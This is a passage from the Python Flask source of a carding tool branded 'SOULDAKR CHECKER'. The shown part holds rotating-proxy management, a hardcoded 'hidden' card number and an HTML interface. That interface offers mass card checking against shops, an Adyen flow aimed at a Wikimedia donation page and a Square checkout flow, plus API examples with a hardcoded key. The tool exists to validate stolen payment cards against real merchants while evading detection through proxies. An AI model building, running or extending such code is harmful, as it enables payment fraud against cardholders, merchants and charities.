from flask import Flask, jsonify, render_template_string, request
import requests
from fake_useragent import UserAgent
import uuid
import time
import re
import random
import string
import os
import logging
import json
import asyncio
import threading
import warnings
from typing import Optional, Dict, Tuple

import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
warnings.filterwarnings("ignore", category=urllib3.exceptions.InsecureRequestWarning)

# ==================== JOIN TELEGRAM ====================
# Telegram: https://t.me/souldakr
# DEVELOPER: SOULDAKR
# =======================================================

logging.basicConfig(level=logging.DEBUG)
logger = logging.getLogger(__name__)

app = Flask(__name__)

# ==================== TEST CARD (HIDDEN) ====================
TEST_CARD = "4031630422575208|01|2030|280"

# ==================== PROXY POOL (ROTATIVO + LIMPIEZA EN VIVO) ====================
PROXY_FILE = os.environ.get("PROXY_FILE", "proxies.txt")
_proxy_lock = threading.Lock()
_proxy_index = 0
_PROXY_POOL: list = []
_DEAD_PROXIES: set = set()


def _normalize_proxy(raw: str) -> str:
    raw = (raw or "").strip()
    if not raw or raw.startswith("#"):
        return ""
    if re.match(r'^(https?|socks[45])://', raw, re.I):
        return raw
    parts = raw.split(":")
    if len(parts) == 4:
        host, port, user, pwd = parts
        return f"http://{user}:{pwd}@{host}:{port}"
    if len(parts) == 2:
        return "http://" + raw
    return ""


def _load_proxies(force: bool = False):
    global _PROXY_POOL
    if not os.path.exists(PROXY_FILE):
        if force:
            logger.warning(f"[proxy] file {PROXY_FILE} not found")
        return
    try:
        mtime = os.path.getmtime(PROXY_FILE)
    except OSError:
        return
    with _proxy_lock:
        if not force and getattr(_load_proxies, "_mtime", 0) == mtime and _PROXY_POOL:
            return
        try:
            with open(PROXY_FILE, encoding="utf-8", errors="ignore") as f:
                lines = f.readlines()
        except OSError:
            return
        seen = set()
        pool = []
        for line in lines:
            p = _normalize_proxy(line)
            if p and p not in seen and p not in _DEAD_PROXIES:
                seen.add(p)
                pool.append(p)
        _PROXY_POOL = pool
        _load_proxies._mtime = mtime
        logger.info(f"[proxy] loaded {len(_PROXY_POOL)} proxies (dead={len(_DEAD_PROXIES)})")


def _pick_proxy() -> Optional[str]:
    global _proxy_index
    _load_proxies()
    with _proxy_lock:
        if not _PROXY_POOL:
            _load_proxies(force=True)
            if not _PROXY_POOL:
                return None
        for _ in range(len(_PROXY_POOL)):
            p = _PROXY_POOL[_proxy_index % len(_PROXY_POOL)]
            _proxy_index += 1
            if p not in _DEAD_PROXIES:
                return p
    return None


def _mark_dead(proxy_url: str, reason: str = ""):
    if not proxy_url:
        return
    with _proxy_lock:
        if proxy_url in _DEAD_PROXIES:
            return
        _DEAD_PROXIES.add(proxy_url)
        try:
            if os.path.exists(PROXY_FILE):
                with open(PROXY_FILE, encoding="utf-8", errors="ignore") as f:
                    lines = [l.strip() for l in f if l.strip()]
                alive = [l for l in lines if _normalize_proxy(l) != proxy_url]
                with open(PROXY_FILE, "w", encoding="utf-8") as f:
                    for l in alive:
                        f.write(l + "\n")
        except Exception as e:
            logger.warning(f"[proxy] reescribir {PROXY_FILE}: {e}")
    logger.warning(f"[proxy] DEAD {proxy_url[:60]} | {reason}")


def _parse_proxy_for_playwright(proxy_url: str) -> Optional[Dict]:
    info = parse_proxy_format(proxy_url)
    if not info:
        return None
    m = re.match(
        r'^(https?|socks[45])://(?:([^:@]+):([^@]+)@)?([^:/]+):(\d+)/?$',
        proxy_url.strip(), re.IGNORECASE
    )
    if not m:
        return None
    scheme, user, pwd, host, port = m.groups()
    obj = {"server": f"{scheme.lower()}://{host}:{port}"}
    if user:
        obj["username"] = user
        obj["password"] = pwd or ""
    return obj


# ==================== HTML TEMPLATE (NUEVO DISEÑO) ====================
HTML_TEMPLATE = r"""
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=yes">
    <title>SOULDAKR CHECKER | Advanced Payment Gateway</title>
    <link href="https://fonts.googleapis.com/css2?family=Sora:wght@300;400;500;600;700;800&family=JetBrains+Mono:wght@400;600&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <style>
        :root{
            --bg:#05060a;
            --bg-2:#0b0d14;
            --panel:rgba(16,18,28,.72);
            --panel-2:rgba(22,25,38,.85);
            --stroke:rgba(120,140,255,.18);
            --stroke-2:rgba(120,140,255,.35);
            --txt:#e8ecff;
            --muted:#8a93b8;
            --violet:#7c5cff;
            --violet-2:#a78bfa;
            --cyan:#22d3ee;
            --pink:#ff4d8d;
            --green:#22c55e;
            --red:#ff4d5e;
            --amber:#ffb020;
            --grad:linear-gradient(135deg,#7c5cff 0%,#22d3ee 55%,#ff4d8d 100%);
            --grad-2:linear-gradient(135deg,#22d3ee 0%,#7c5cff 100%);
            --shadow:0 20px 60px rgba(0,0,0,.55);
            --radius:18px;
        }
        *{margin:0;padding:0;box-sizing:border-box}
        html{scroll-behavior:smooth}
        body{
            font-family:'Sora',sans-serif;
            background:var(--bg);
            color:var(--txt);
            overflow-x:hidden;
            min-height:100vh;
            position:relative;
        }
        /* Fondo animado */
        .aurora{
            position:fixed;inset:0;z-index:-3;
            background:
                radial-gradient(900px 500px at 10% -10%, rgba(124,92,255,.28), transparent 60%),
                radial-gradient(800px 500px at 100% 0%, rgba(34,211,238,.20), transparent 60%),
                radial-gradient(700px 600px at 50% 120%, rgba(255,77,141,.18), transparent 60%),
                var(--bg);
            animation:auroraShift 18s ease-in-out infinite alternate;
        }
        @keyframes auroraShift{
            0%{filter:hue-rotate(0deg) saturate(1)}
            100%{filter:hue-rotate(25deg) saturate(1.15)}
        }
        .grid-bg{
            position:fixed;inset:0;z-index:-2;opacity:.35;
            background-image:
                linear-gradient(rgba(124,92,255,.08) 1px, transparent 1px),
                linear-gradient(90deg, rgba(34,211,238,.07) 1px, transparent 1px);
            background-size:44px 44px;
            mask-image:radial-gradient(ellipse at 50% 0%, #000 40%, transparent 85%);
            animation:gridDrift 24s linear infinite;
        }
        @keyframes gridDrift{to{background-position:44px 44px}}
        .blob{
            position:fixed;border-radius:50%;filter:blur(90px);z-index:-1;pointer-events:none;
            animation:blobFloat 14s ease-in-out infinite alternate;
        }
        .blob.b1{width:340px;height:340px;background:rgba(124,92,255,.35);top:-120px;left:-80px}
        .blob.b2{width:420px;height:420px;background:rgba(34,211,238,.25);bottom:-180px;right:-120px;animation-delay:-4s}
        .blob.b3{width:260px;height:260px;background:rgba(255,77,141,.22);top:40%;left:60%;animation-delay:-8s}
        @keyframes blobFloat{
            0%{transform:translate(0,0) scale(1)}
            100%{transform:translate(40px,-30px) scale(1.15)}
        }
        .container{width:100%;max-width:1400px;margin:0 auto;padding:clamp(12px,3vw,24px);position:relative;z-index:5}

        /* Header */
        .topbar{
            display:flex;justify-content:space-between;align-items:center;gap:16px;
            padding:clamp(16px,3vw,26px) 0;flex-wrap:wrap;
            border-bottom:1px solid var(--stroke);margin-bottom:clamp(18px,3vw,30px);
        }
        .brand{display:flex;align-items:center;gap:12px;flex-wrap:wrap}
        .brand-mark{
            width:46px;height:46px;border-radius:14px;display:grid;place-items:center;
            background:var(--grad);color:#fff;font-size:1.3rem;
            box-shadow:0 10px 30px rgba(124,92,255,.45);
            animation:markPulse 3s ease-in-out infinite;
        }
        @keyframes markPulse{
            0%,100%{box-shadow:0 10px 30px rgba(124,92,255,.45)}
            50%{box-shadow:0 10px 45px rgba(34,211,238,.65)}
        }
        .brand-title{
            font-size:clamp(1.25rem,4vw,1.9rem);font-weight:800;letter-spacing:.5px;
            background:var(--grad);-webkit-background-clip:text;background-clip:text;
            -webkit-text-fill-color:transparent;
        }
        .brand-sub{font-size:.72rem;color:var(--muted);letter-spacing:2px;text-transform:uppercase}
        .chip{
            display:inline-flex;align-items:center;gap:7px;
            padding:7px 14px;border-radius:999px;font-size:.78rem;font-weight:600;
            background:rgba(124,92,255,.12);border:1px solid var(--stroke-2);color:var(--violet-2);
        }
        .chip .dot{width:8px;height:8px;border-radius:50%;background:var(--green);box-shadow:0 0 12px var(--green);animation:dotPulse 1.8s infinite}
        @keyframes dotPulse{0%,100%{opacity:1}50%{opacity:.35}}

        /* Tabs */
        .tabs{
            display:flex;gap:8px;flex-wrap:wrap;
            background:var(--panel);backdrop-filter:blur(18px);
            border:1px solid var(--stroke);border-radius:16px;
            padding:8px;margin-bottom:clamp(18px,3vw,28px);
        }
        .tab{
            flex:1 1 130px;min-width:110px;display:flex;align-items:center;justify-content:center;gap:8px;
            padding:12px 10px;border-radius:12px;cursor:pointer;font-weight:600;
            color:var(--muted);font-size:clamp(.78rem,2vw,.92rem);
            transition:.28s cubic-bezier(.4,0,.2,1);user-select:none;
            border:1px solid transparent;
        }
        .tab i{font-size:1rem}
        .tab:hover{color:var(--txt);background:rgba(124,92,255,.10);transform:translateY(-2px)}
        .tab.active{
            background:var(--grad);color:#0a0a12;
            box-shadow:0 10px 28px rgba(124,92,255,.40);
            transform:translateY(-2px);
        }
        .tab.active i{color:#0a0a12}

        /* Cards */
        .card{
            background:var(--panel);backdrop-filter:blur(20px);
            border:1px solid var(--stroke);border-radius:var(--radius);
            padding:clamp(18px,3.5vw,34px);margin-bottom:22px;
            box-shadow:var(--shadow);position:relative;overflow:hidden;
            animation:cardIn .5s ease both;
        }
        @keyframes cardIn{from{opacity:0;transform:translateY(14px)}to{opacity:1;transform:none}}
        .card::before{
            content:'';position:absolute;top:0;left:0;right:0;height:2px;
            background:var(--grad);opacity:.85;
        }
        .card-head{display:flex;justify-content:space-between;align-items:center;gap:14px;flex-wrap:wrap;margin-bottom:clamp(16px,2.5vw,24px)}
        .card-head h3{
            font-size:clamp(1.05rem,3.2vw,1.5rem);font-weight:700;display:flex;align-items:center;gap:10px;
        }
        .card-head h3 i{color:var(--violet-2)}
        .pill{
            padding:6px 14px;border-radius:999px;font-size:.75rem;font-weight:600;
            background:rgba(34,211,238,.12);border:1px solid rgba(34,211,238,.4);color:var(--cyan);
        }

        /* Inputs */
        .field{margin-bottom:clamp(14px,2.5vw,20px)}
        .field label{
            display:flex;align-items:center;gap:8px;margin-bottom:9px;
            font-size:.8rem;font-weight:600;letter-spacing:.6px;text-transform:uppercase;
            color:var(--violet-2);
        }
        .input, textarea.input, select.input{
            width:100%;padding:clamp(11px,2.2vw,15px) clamp(13px,2.5vw,18px);
            background:rgba(8,10,18,.72);border:1px solid var(--stroke);
            border-radius:12px;color:var(--txt);font-family:inherit;font-size:clamp(.86rem,2vw,.96rem);
            transition:.25s;outline:none;
        }
        .input:focus{
            border-color:var(--violet);background:rgba(18,20,32,.9);
            box-shadow:0 0 0 4px rgba(124,92,255,.18);
        }
        textarea.input{min-height:130px;resize:vertical;font-family:'JetBrains Mono',monospace;font-size:.82rem;line-height:1.6}
        select.input[multiple]{min-height:88px}
        select.input option{padding:6px;background:#0b0d14}

        /* Buttons */
        .btn-row{display:flex;gap:12px;flex-wrap:wrap;margin-top:6px}
        .btn{
            display:inline-flex;align-items:center;justify-content:center;gap:9px;
            padding:clamp(11px,2.2vw,14px) clamp(18px,3.5vw,28px);
            border:none;border-radius:12px;font-family:inherit;font-weight:700;
            font-size:clamp(.84rem,2vw,.94rem);cursor:pointer;transition:.25s;
            position:relative;overflow:hidden;width:fit-content;
        }
        .btn::after{
            content:'';position:absolute;inset:0;background:linear-gradient(120deg,transparent,rgba(255,255,255,.28),transparent);
            transform:translateX(-120%);transition:.55s;
        }
        .btn:hover::after{transform:translateX(120%)}
        .btn-primary{background:var(--grad);color:#08080f;box-shadow:0 10px 28px rgba(124,92,255,.38)}
        .btn-primary:hover{transform:translateY(-3px);box-shadow:0 16px 38px rgba(124,92,255,.55)}
        .btn-ghost{background:transparent;border:1px solid var(--stroke-2);color:var(--violet-2)}
        .btn-ghost:hover{background:rgba(124,92,255,.12);transform:translateY(-3px)}
        .btn-danger{background:rgba(255,77,94,.14);border:1px solid rgba(255,77,94,.55);color:var(--red)}
        .btn-danger:hover{background:rgba(255,77,94,.26);transform:translateY(-3px)}
        .btn:disabled{opacity:.45;cursor:not-allowed;transform:none!important}

        /* Status messages */
        .msg{
            padding:13px 16px;border-radius:12px;margin:14px 0;font-size:.86rem;font-weight:500;
            display:flex;align-items:center;gap:10px;
            background:rgba(124,92,255,.10);border:1px solid rgba(124,92,255,.35);color:var(--violet-2);
        }
        .msg.ok{background:rgba(34,197,94,.10);border-color:rgba(34,197,94,.45);color:#4ade80}
        .msg.err{background:rgba(255,77,94,.10);border-color:rgba(255,77,94,.45);color:#ff7a86}
        .msg.warn{background:rgba(255,176,32,.10);border-color:rgba(255,176,32,.45);color:var(--amber)}

        /* Proxy stats */
        .stats{display:grid;grid-template-columns:repeat(auto-fit,minmax(110px,1fr));gap:12px;margin:16px 0}
        .stat{
            background:var(--panel-2);border:1px solid var(--stroke);border-radius:14px;
            padding:clamp(12px,2.4vw,20px);text-align:center;transition:.25s;
        }
        .stat:hover{transform:translateY(-3px);border-color:var(--stroke-2)}
        .stat-val{font-size:clamp(1.1rem,3.5vw,1.7rem);font-weight:800;background:var(--grad);-webkit-background-clip:text;background-clip:text;-webkit-text-fill-color:transparent}
        .stat-lbl{font-size:.7rem;color:var(--muted);letter-spacing:1.4px;text-transform:uppercase;margin-top:4px}

        .proxy-list{max-height:220px;overflow-y:auto;display:flex;flex-direction:column;gap:8px;margin-top:14px}
        .proxy-list::-webkit-scrollbar{width:7px}
        .proxy-list::-webkit-scrollbar-thumb{background:var(--violet);border-radius:10px}
        .proxy-row{
            display:flex;justify-content:space-between;align-items:center;gap:10px;flex-wrap:wrap;
            padding:10px 13px;border-radius:10px;background:rgba(8,10,18,.55);
            border:1px solid var(--stroke);font-size:.82rem;
            animation:rowIn .3s ease both;
        }
        @keyframes rowIn{from{opacity:0;transform:translateX(-8px)}to{opacity:1;transform:none}}
        .proxy-row.ok{border-left:4px solid var(--green)}
        .proxy-row.bad{border-left:4px solid var(--red);opacity:.55}
        .tag{padding:3px 10px;border-radius:999px;font-size:.7rem;font-weight:700}
        .tag.ok{background:rgba(34,197,94,.16);color:#4ade80;border:1px solid rgba(34,197,94,.4)}
        .tag.bad{background:rgba(255,77,94,.16);color:#ff7a86;border:1px solid rgba(255,77,94,.4)}

        /* Result boxes */
        .results{display:flex;flex-direction:column;gap:16px;margin-top:22px}
        .rbox{
            border-radius:14px;overflow:hidden;border:1px solid var(--stroke);
            background:rgba(8,10,18,.62);animation:cardIn .4s ease both;
        }
        .rbox.approved{border-color:rgba(34,197,94,.55);box-shadow:0 0 26px rgba(34,197,94,.14)}
        .rbox.threed{border-color:rgba(34,211,238,.55);box-shadow:0 0 26px rgba(34,211,238,.14)}
        .rbox.declined{border-color:rgba(255,77,94,.55);box-shadow:0 0 26px rgba(255,77,94,.14)}
        .rbox.working{border-color:rgba(34,197,94,.55);box-shadow:0 0 26px rgba(34,197,94,.14)}
        .rbox.dead{border-color:rgba(255,77,94,.55);box-shadow:0 0 26px rgba(255,77,94,.14)}
        .rbox-head{
            display:flex;justify-content:space-between;align-items:center;gap:10px;flex-wrap:wrap;
            padding:11px 15px;background:rgba(0,0,0,.35);border-bottom:1px solid var(--stroke);
        }
        .rbox-title{display:flex;align-items:center;gap:8px;font-weight:700;font-size:clamp(.9rem,2.4vw,1.05rem)}
        .rbox-title.approved{color:#4ade80}
        .rbox-title.threed{color:var(--cyan)}
        .rbox-title.declined{color:#ff7a86}
        .rbox-title.working{color:#4ade80}
        .rbox-title.dead{color:#ff7a86}
        .rbox-count{background:rgba(255,255,255,.08);padding:2px 10px;border-radius:999px;font-size:.78rem}
        .copy-btn{
            background:transparent;border:1px solid currentColor;color:inherit;
            padding:5px 12px;border-radius:8px;cursor:pointer;font-size:.74rem;font-weight:600;
            display:flex;align-items:center;gap:6px;transition:.22s;font-family:inherit;
        }
        .copy-btn:hover{background:rgba(255,255,255,.08);transform:translateY(-1px)}
        .rbox-body{padding:12px 14px;max-height:280px;overflow-y:auto}
        .rbox-body::-webkit-scrollbar{width:7px}
        .rbox-body::-webkit-scrollbar-thumb{background:var(--violet);border-radius:10px}
        .r-item{
            background:rgba(0,0,0,.28);border-radius:9px;padding:9px 12px;margin-bottom:7px;
            border-left:3px solid var(--violet);font-family:'JetBrains Mono',monospace;
            font-size:clamp(.72rem,1.8vw,.82rem);word-break:break-all;
            animation:rowIn .3s ease both;
        }
        .r-item.approved-item{border-left-color:var(--green)}
        .r-item.threed-item{border-left-color:var(--cyan)}
        .r-item.declined-item{border-left-color:var(--red)}
        .r-item .lbl{color:var(--cyan);margin-bottom:2px}
        .r-item .resp{color:var(--muted);font-size:.76rem;margin:2px 0}

        /* Progress */
        .progress-wrap{margin:16px 0;display:none}
        .progress-info{display:flex;justify-content:space-between;gap:10px;flex-wrap:wrap;margin-bottom:8px;font-size:.82rem;color:var(--muted)}
        .progress-bar{height:9px;background:rgba(124,92,255,.14);border-radius:999px;overflow:hidden}
        .progress-fill{height:100%;width:0%;background:var(--grad);border-radius:999px;transition:width .35s ease;box-shadow:0 0 14px rgba(124,92,255,.6)}

        /* Telegram float */
        .tg-float{position:fixed;bottom:26px;right:26px;z-index:999}
        .tg-float a{
            display:grid;place-items:center;width:56px;height:56px;border-radius:50%;
            background:var(--panel-2);border:2px solid var(--cyan);color:var(--cyan);
            font-size:1.6rem;text-decoration:none;transition:.28s;
            box-shadow:0 8px 26px rgba(34,211,238,.35);backdrop-filter:blur(10px);
        }
        .tg-float a:hover{background:var(--cyan);color:#08080f;transform:scale(1.12) rotate(6deg);box-shadow:0 0 32px rgba(34,211,238,.7)}

        footer{margin-top:46px;padding:26px 0;border-top:1px solid var(--stroke);text-align:center;color:var(--muted);font-size:.78rem}
        footer b{background:var(--grad);-webkit-background-clip:text;background-clip:text;-webkit-text-fill-color:transparent}

        @media(max-width:720px){
            .tab{flex:1 1 100%}
            .btn-row{flex-direction:column}
            .btn{width:100%}
            .rbox-head{flex-direction:column;align-items:flex-start}
            .copy-btn{width:100%;justify-content:center}
        }
    </style>
</head>
<body>
    <div class="aurora"></div>
    <div class="grid-bg"></div>
    <div class="blob b1"></div>
    <div class="blob b2"></div>
    <div class="blob b3"></div>

    <div class="tg-float">
        <a href="https://t.me/souldakr" target="_blank" title="Telegram"><i class="fab fa-telegram"></i></a>
    </div>

    <div class="container">
        <div class="topbar">
            <div class="brand">
                <div class="brand-mark"><i class="fas fa-bolt"></i></div>
                <div>
                    <div class="brand-title">SOULDAKR CHECKER</div>
                    <div class="brand-sub">Advanced Payment Gateway · v4.0</div>
                </div>
            </div>
            <div style="display:flex;gap:10px;flex-wrap:wrap">
                <span class="chip"><span class="dot"></span> API ONLINE</span>
                <span class="chip"><i class="fas fa-shield-alt"></i> PROXY READY</span>
            </div>
        </div>

        <div class="tabs">
            <div class="tab" onclick="switchTab('proxy',this)"><i class="fas fa-network-wired"></i> PROXY HUB</div>
            <div class="tab" onclick="switchTab('tester',this)"><i class="fas fa-globe"></i> SITE TESTER</div>
            <div class="tab active" onclick="switchTab('mass',this)"><i class="fas fa-bolt"></i> MASS CHECKER</div>
            <div class="tab" onclick="switchTab('ady',this)"><i class="fas fa-credit-card"></i> ADYEN</div>
            <div class="tab" onclick="switchTab('square',this)"><i class="fas fa-square"></i> SQUARE</div>
            <div class="tab" onclick="switchTab('api',this)"><i class="fas fa-code"></i> API</div>
        </div>

        <!-- PROXY HUB -->
        <div id="proxy-tab" class="tab-content" style="display:none">
            <div class="card">
                <div class="card-head">
                    <h3><i class="fas fa-network-wired"></i> PROXY HUB <span class="pill">MAX 100</span></h3>
                </div>
                <div class="msg" id="proxy-msg">⚠️ Agrega y prueba proxies</div>
                <div class="field">
                    <label><i class="fas fa-list"></i> LISTA DE PROXIES (uno por línea)</label>
                    <textarea id="proxy-input" class="input" placeholder="192.168.1.1:8080&#10;user:pass@192.168.1.1:8080&#10;socks5://192.168.1.1:1080"></textarea>
                </div>
                <div class="btn-row">
                    <button class="btn btn-primary" onclick="testAllProxies()"><i class="fas fa-sync-alt"></i> TEST PROXIES</button>
                    <button class="btn btn-ghost" onclick="clearProxies()"><i class="fas fa-trash"></i> CLEAR</button>
                </div>
                <div class="stats">
                    <div class="stat"><div class="stat-val" id="p-total">0</div><div class="stat-lbl">TOTAL</div></div>
                    <div class="stat"><div class="stat-val" id="p-ok">0</div><div class="stat-lbl">WORKING</div></div>
                    <div class="stat"><div class="stat-val" id="p-bad">0</div><div class="stat-lbl">DEAD</div></div>
                </div>
                <div class="proxy-list" id="proxy-list"></div>
            </div>
        </div>

        <!-- SITE TESTER -->
        <div id="tester-tab" class="tab-content" style="display:none">
            <div class="card">
                <div class="card-head">
                    <h3><i class="fas fa-globe"></i> SITE TESTER <span class="pill">MAX 50</span></h3>
                    <span class="pill">PROXY REQUIRED</span>
                </div>
                <div class="msg" id="tester-msg">⚠️ Prueba proxies primero en PROXY HUB</div>
                <div class="field">
                    <label><i class="fas fa-globe"></i> SITES (uno por línea)</label>
                    <textarea id="tester-sites" class="input" placeholder="shop1.com&#10;shop2.com&#10;shop3.com"></textarea>
                </div>
                <div class="btn-row">
                    <button class="btn btn-primary" onclick="testSites()"><i class="fas fa-search"></i> TEST SITES</button>
                    <button class="btn btn-ghost" onclick="clearTesterResults()"><i class="fas fa-trash"></i> CLEAR</button>
                </div>
                <div class="progress-wrap" id="tester-progress">
                    <div class="progress-info"><span>TESTING SITES...</span><span id="tester-progress-count">0/0</span></div>
                </div>
                <div class="results" id="tester-results"></div>
            </div>
        </div>

        <!-- MASS CHECKER -->
        <div id="mass-tab" class="tab-content" style="display:block">
            <div class="card">
                <div class="card-head">
                    <h3><i class="fas fa-bolt"></i> MASS CHECKER <span class="pill">MAX 1000</span></h3>
                </div>
                <div class="msg ok" id="mass-ready" style="display:none">✅ Listo para checkear tarjetas</div>
                <div class="msg err" id="mass-error" style="display:none">❌ Sin recursos. Agrega proxies y sites primero.</div>

                <div class="field">
                    <label><i class="fas fa-globe"></i> SITES (working)</label>
                    <select id="mass-site-select" class="input" multiple size="3"><option value="">No working sites</option></select>
                </div>
                <div class="field">
                    <label><i class="fas fa-network-wired"></i> PROXIES (working)</label>
                    <select id="mass-proxy-select" class="input" multiple size="3"><option value="">No working proxies</option></select>
                </div>
                <div class="field">
                    <label><i class="fas fa-credit-card"></i> CARDS (una por línea)</label>
                    <textarea id="mass-cards" class="input" placeholder="4242424242424242|12|25|123&#10;4000000000000002|12|25|123"></textarea>
                </div>
                <div class="btn-row">
                    <button class="btn btn-primary" onclick="startMassCheck()"><i class="fas fa-play"></i> START</button>
                    <button class="btn btn-ghost" onclick="clearMassResults()"><i class="fas fa-trash"></i> CLEAR</button>
                    <button class="btn btn-danger" id="mass-stop-btn" onclick="stopMassCheck()" style="display:none"><i class="fas fa-stop"></i> STOP</button>
                </div>

                <div class="progress-wrap" id="mass-progress">
                    <div class="progress-info">
                        <span>PROGRESS: <b id="mass-progress-count">0/0</b></span>
                        <span>✅ <b id="mass-approved">0</b> · 3D <b id="mass-threed">0</b> · ❌ <b id="mass-declined">0</b></span>
                    </div>
                    <div class="progress-bar"><div class="progress-fill" id="mass-progress-bar"></div></div>
                </div>

                <div id="mass-status"></div>
                <div class="results" id="mass-results"></div>
                <div id="mass-continue-wrap" style="margin-top:16px;display:none">
                    <button class="btn btn-primary" onclick="continueMassCheck()"><i class="fas fa-play"></i> CONTINUE</button>
                </div>
            </div>
        </div>

        <!-- ADYEN -->
        <div id="ady-tab" class="tab-content" style="display:none">
            <div class="card">
                <div class="card-head">
                    <h3><i class="fas fa-credit-card"></i> ADYEN / WIKIMEDIA</h3>
                </div>
                <div class="msg" id="ady-msg">⚠️ Proxy opcional (directo si no se proporciona)</div>
                <div class="field">
                    <label><i class="fas fa-link"></i> CHECKOUT URL</label>
                    <input id="ady-url" class="input" type="text" value="https://payments.wikimedia.org/index.php?title=Special:AdyenCheckoutGateway&amp;appeal=JimmyQuote&amp;country=US&amp;currency=USD&amp;payment_method=cc&amp;recurring=0&amp;uselang=es-419&amp;amount=1.35&amp;wmf_medium=spontaneous&amp;wmf_campaign=spontaneous&amp;wmf_source=fr-redir.default%7Edefault%7Edefault%7Edefault%7Econtrol.cc&amp;wmf_key=vw_1360%7Evh_643%7EotherAmt_1%7Eptf_1%7Etime_27">
                </div>
                <div class="field">
                    <label><i class="fas fa-credit-card"></i> CARDS (una por línea)</label>
                    <textarea id="ady-cards" class="input" placeholder="4242424242424242|12|25|123"></textarea>
                </div>
                <div class="btn-row">
                    <button class="btn btn-primary" onclick="startAdyen()"><i class="fas fa-play"></i> START ADYEN</button>
                    <button class="btn btn-ghost" onclick="clearAdyenResults()"><i class="fas fa-trash"></i> CLEAR</button>
                </div>
                <div class="progress-wrap" id="ady-progress">
                    <div class="progress-info"><span>TESTING ADYEN...</span><span id="ady-progress-count">0/0</span></div>
                </div>
                <div class="results" id="ady-results"></div>
            </div>
        </div>

        <!-- SQUARE -->
        <div id="square-tab" class="tab-content" style="display:none">
            <div class="card">
                <div class="card-head">
                    <h3><i class="fas fa-square"></i> SQUARE CHECKOUT</h3>
                    <span class="pill">PLAYWRIGHT FLOW</span>
                </div>
                <div class="msg" id="square-msg">⚠️ Proxy opcional (usa pool si está disponible)</div>
                <div class="field">
                    <label><i class="fas fa-link"></i> SQUARE CHECKOUT URL</label>
                    <input id="square-url" class="input" type="text" placeholder="https://checkout.square.site/merchant/MLXXXX/checkout/XXXX">
                </div>
                <div class="field">
                    <label><i class="fas fa-dollar-sign"></i> AMOUNT (USD)</label>
                    <input id="square-amount" class="input" type="number" value="5" min="1" step="1">
                </div>
                <div class="field">
                    <label><i class="fas fa-map-pin"></i> ZIP CODE (opcional)</label>
                    <input id="square-zip" class="input" type="text" placeholder="10001">
                </div>
                <div class="field">
                    <label><i class="fas fa-credit-card"></i> CARDS (una por línea - máx 50)</label>
                    <textarea id="square-cards" class="input" placeholder="4242424242424242|12|25|123"></textarea>
                </div>
                <div class="btn-row">
                    <button class="btn btn-primary" onclick="startSquare()"><i class="fas fa-play"></i> START SQUARE</button>
                    <button class="btn btn-ghost" onclick="clearSquareResults()"><i class="fas fa-trash"></i> CLEAR</button>
                    <button class="btn btn-danger" id="square-stop-btn" onclick="stopSquare()" style="display:none"><i class="fas fa-stop"></i> STOP</button>
                </div>
                <div class="progress-wrap" id="square-progress">
                    <div class="progress-info">
                        <span>PROCESSING SQUARE...</span>
                        <span id="square-progress-count">0/0</span>
                    </div>
                    <div class="progress-bar"><div class="progress-fill" id="square-progress-bar"></div></div>
                </div>
                <div class="results" id="square-results"></div>
            </div>
        </div>

        <!-- API -->
        <div id="api-tab" class="tab-content" style="display:none">
            <div class="card">
                <div class="card-head">
                    <h3><i class="fas fa-code"></i> API DOCUMENTATION</h3>
                    <span class="pill">SOULDAKR API</span>
                </div>

                <div class="rbox" style="margin-bottom:16px">
                    <div class="rbox-head"><div class="rbox-title" style="color:var(--violet-2)">MASS CHECK API</div></div>
                    <div class="rbox-body">
                        <p><b>Endpoint:</b> /mass</p>
                        <p><b>Method:</b> GET</p>
                        <p><b>API Key:</b> souldakr_2026</p>
                        <p><b>Parameters:</b></p>
                        <ul style="margin-left:18px">
                            <li><code>key</code> — API Key (souldakr_2026)</li>
                            <li><code>site</code> — Target domain</li>
                            <li><code>proxy</code> — Proxy (opcional si pool activo)</li>
                            <li><code>cards</code> — Comma-separated cards</li>
                        </ul>
                        <div style="background:rgba(0,0,0,.35);padding:12px;border-radius:10px;font-family:'JetBrains Mono',monospace;margin:10px 0;word-break:break-all;font-size:.78rem">
                            https://souldakr.servepics.com/mass?key=souldakr_2026&amp;site=example.com&amp;proxy=192.168.1.1:8080&amp;cards=424242|12|25|123
                        </div>
                        <button class="copy-btn" onclick="copyToClipboard('https://souldakr.servepics.com/mass?key=souldakr_2026&site=example.com&proxy=192.168.1.1:8080&cards=424242|12|25|123')"><i class="fas fa-copy"></i> COPY</button>
                    </div>
                </div>

                <div class="rbox" style="margin-bottom:16px">
                    <div class="rbox-head"><div class="rbox-title" style="color:var(--violet-2)">SITE TESTER API</div></div>
                    <div class="rbox-body">
                        <p><b>Endpoint:</b> /test_sites</p>
                        <p><b>Method:</b> GET</p>
                        <p><b>API Key:</b> souldakr_2026</p>
                        <div style="background:rgba(0,0,0,.35);padding:12px;border-radius:10px;font-family:'JetBrains Mono',monospace;margin:10px 0;word-break:break-all;font-size:.78rem">
                            https://souldakr.servepics.com/test_sites?key=souldakr_2026&amp;proxy=192.168.1.1:8080&amp;sites=shop1.com,shop2.com
                        </div>
                        <button class="copy-btn" onclick="copyToClipboard('https://souldakr.servepics.com/test_sites?key=souldakr_2026&proxy=192.168.1.1:8080&sites=shop1.com,shop2.com')"><i class="fas fa-copy"></i> COPY</button>
                    </div>
                </div>

                <div class="rbox">
                    <div class="rbox-head"><div class="rbox-title" style="color:var(--violet-2)">SQUARE API</div></div>
                    <div class="rbox-body">
                        <p><b>Endpoint:</b> /square</p>
                        <p><b>Method:</b> GET</p>
                        <p><b>API Key:</b> souldakr_2026</p>
                        <p><b>Parameters:</b></p>
                        <ul style="margin-left:18px">
                            <li><code>url</code> — Square checkout URL</li>
                            <li><code>cc</code> — Card NUMBER|MM|YY|CVV</li>
                            <li><code>amount</code> — Amount USD (opcional, default 5)</li>
                            <li><code>proxy</code> — Proxy (opcional)</li>
                            <li><code>zip</code> — ZIP code (opcional)</li>
                        </ul>
                        <div style="background:rgba(0,0,0,.35);padding:12px;border-radius:10px;font-family:'JetBrains Mono',monospace;margin:10px 0;word-break:break-all;font-size:.78rem">
                            https://souldakr.servepics.com/square?key=souldakr_2026&amp;url=SQUARE_URL&amp;cc=4242424242424242|12|25|123&amp;amount=5
                        </div>
